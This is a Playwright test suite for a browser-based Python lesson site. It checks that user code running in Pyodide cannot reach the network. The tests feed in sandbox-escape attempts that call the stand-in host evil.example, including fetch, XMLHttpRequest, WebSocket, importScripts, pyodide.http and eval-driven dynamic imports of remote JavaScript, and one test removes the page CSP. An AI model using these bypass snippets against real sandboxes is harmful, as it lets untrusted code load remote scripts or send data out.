import { test, expect, type Page } from '@playwright/test';
import { setCode, runAndWait } from './helpers';

/**
 * 网络拒绝桩绕过测试（真实浏览器）：
 * 尝试各种替代路径发出网络请求，断言：所有路径被拦截，外部网络请求为零。
 * B 系列（无 CSP）验证「即使部署者未启用 CSP」，远程代码加载路径仍受 CORS 约束。
 */

const s1 = 'lesson-1-step-1';
const s2 = 'lesson-1-step-2';
const s3 = 'lesson-1-step-3';
const s4 = 'lesson-1-step-4';

const atStep4 = {
  currentLessonId: 'lesson-1',
  currentStepIndex: 3,
  codeByStep: {
    [s1]: 'print("Hello, World!")\n',
    [s2]: 'print("你好，小明！")\n',
    [s3]: 'name = "小红"\nprint("你好，" + name + "！")\n',
    [s4]: '# 在这里写下你的程序\n',
  },
  passedSteps: { [s1]: true, [s2]: true, [s3]: true },
  everValidated: { [s1]: true, [s2]: true, [s3]: true },
  revealedHints: {},
};

async function preset(page: Page, state: Record<string, unknown>) {
  await page.addInitScript((s) => {
    localStorage.setItem('pyw-course-v1', JSON.stringify({ state: { ...s, welcomeDismissed: true }, version: 0 }));
  }, state);
}

async function stripCsp(page: Page) {
  await page.route('**/*', async (route) => {
    const url = route.request().url();
    const isDoc = route.request().resourceType() === 'document' || url.endsWith('.html');
    if (isDoc) {
      const res = await route.fetch();
      const headers = { ...res.headers() };
      delete headers['content-security-policy'];
      await route.fulfill({ response: res, headers });
    } else {
      await route.continue();
    }
  });
}

async function openRawError(page: Page) {
  const toggle = page.getByRole('button', { name: '查看详细错误' });
  if (await toggle.count()) await toggle.click();
  const pre = page.locator('.raw-error-pre');
  if (await pre.count()) return (await pre.innerText()).trim();
  return '';
}

/** 收集请求，过滤出「外部」（非本机应用）URL */
function externalRequests(requests: string[]): string[] {
  return requests.filter(
    (u) => !u.startsWith('http://127.0.0.1:4173') && !u.startsWith('http://localhost:4173'),
  );
}

test.describe('网络拒绝桩绕过（严格 CSP）', () => {
  test('N1. 重赋值 js.fetch 后调用：无网络请求', async ({ page }) => {
    const requests: string[] = [];
    await page.on('request', (r) => requests.push(r.url()));
    await preset(page, atStep4);
    await page.goto('/');
    // 把 fetch 覆盖成 Python 函数（仅本地），再"请求"
    await setCode(page, 'import js\njs.fetch = lambda url: "已覆盖，不发请求"\nprint(js.fetch("http://evil.example/"))');
    await runAndWait(page);
    await expect(page.locator('.stdout-pre')).toContainText('已覆盖，不发请求');
    expect(externalRequests(requests)).toEqual([]);
  });

  test('N2. 保存可达引用后再调用 fetch：仍是拒绝桩', async ({ page }) => {
    const requests: string[] = [];
    await page.on('request', (r) => requests.push(r.url()));
    await preset(page, atStep4);
    await page.goto('/');
    await setCode(page, 'from js import fetch\nf = fetch\nf("http://evil.example/x")');
    await runAndWait(page);
    const raw = await openRawError(page);
    expect(raw).toContain('网络访问已禁用');
    expect(externalRequests(requests)).toEqual([]);
  });

  test('N3. 通过 pyodide.http 请求网络：被拒绝桩拦截，无外部请求', async ({ page }) => {
    const requests: string[] = [];
    await page.on('request', (r) => requests.push(r.url()));
    await preset(page, atStep4);
    await page.goto('/');
    // pyodide.http 基于 js.fetch 实现；同步 API open_url 触发 fetch → 拒绝桩
    await setCode(page, 'import pyodide.http\npyodide.http.open_url("http://evil.example/")');
    await runAndWait(page);
    // 无论以何种错误形态失败（拒绝桩 JsError 或 pyodide 异步限制），
    // 都不能发出外部网络请求，也不能"成功"。
    expect(externalRequests(requests)).toEqual([]);
    const panel = await page.locator('.output-panel').innerText();
    expect(panel).not.toContain('✅');
    expect(panel).not.toContain('🎉');
  });

  test('N4. 尝试恢复 XMLHttpRequest / WebSocket / importScripts：不可恢复', async ({ page }) => {
    await preset(page, atStep4);
    await page.goto('/');
    for (const name of ['XMLHttpRequest', 'WebSocket', 'importScripts']) {
      await setCode(page, `from js import ${name}\n${name}("http://evil.example/")`);
      await runAndWait(page);
      const raw = await openRawError(page);
      expect(raw, `${name} 应被拒绝`).toContain('网络访问已禁用');
    }
  });

  test('N5. 动态导入远程 JavaScript（严格 CSP）：eval 被拦，无外部请求', async ({ page }) => {
    const requests: string[] = [];
    await page.on('request', (r) => requests.push(r.url()));
    await preset(page, atStep4);
    await page.goto('/');
    await setCode(page, 'import js\njs.eval("import(\'https://evil.example/x.js\')")');
    await runAndWait(page);
    // CSP 下 js.eval 本身被阻止（EvalError），动态 import 无从执行
    expect(externalRequests(requests)).toEqual([]);
  });

  test('N6. 使用 data: URL 创建可执行模块（严格 CSP）：不产生网络请求', async ({ page }) => {
    const requests: string[] = [];
    await page.on('request', (r) => requests.push(r.url()));
    await preset(page, atStep4);
    await page.goto('/');
    await setCode(page, 'import js\njs.eval("import(\'data:text/javascript,1+1\')")');
    await runAndWait(page);
    expect(externalRequests(requests)).toEqual([]);
  });

  test('N7. 全部绕过尝试后（严格 CSP）：外部网络请求为零', async ({ page }) => {
    const requests: string[] = [];
    await page.on('request', (r) => requests.push(r.url()));
    await preset(page, atStep4);
    await page.goto('/');
    const attacks = [
      'from js import fetch\nfetch("http://evil.example/")',
      'from js import XMLHttpRequest\nXMLHttpRequest("http://evil.example/")',
      'from js import WebSocket\nWebSocket("ws://evil.example/")',
      'from js import importScripts\nimportScripts("http://evil.example/x.js")',
      'import js\njs.eval("import(\'https://evil.example/x.js\')")',
      'import pyodide.http\npyodide.http.open_url("http://evil.example/")',
    ];
    for (const code of attacks) {
      await setCode(page, code);
      await runAndWait(page);
    }
    expect(externalRequests(requests)).toEqual([]);
  });
});

test.describe('网络拒绝桩绕过（页面 CSP 被移除，worker 级 CSP 兜底）', () => {
  test('N8. 页面无 CSP 时：worker.js 响应头 CSP 仍阻止 eval，动态 import 不可达，外部请求为零', async ({ page }) => {
    const requests: string[] = [];
    await page.on('request', (r) => requests.push(r.url()));
    await stripCsp(page); // 移除页面 CSP，模拟部分部署场景
    await preset(page, atStep4);
    await page.goto('/');
    // 动态 import 远程脚本（唯一可能的网络路径：经 eval 触发）
    await setCode(page, 'import js\njs.eval("import(\'http://127.0.0.1:9/nonexistent.js\')")');
    await runAndWait(page);
    // 实测 Chrome/Edge：dedicated worker 不继承页面 CSP，其 CSP 取决于 worker.js
    // 自身响应头；serve.mjs 对 worker.js 同样附加 CSP → eval 被阻止 → 无外部请求。
    expect(externalRequests(requests)).toEqual([]);
  });
});
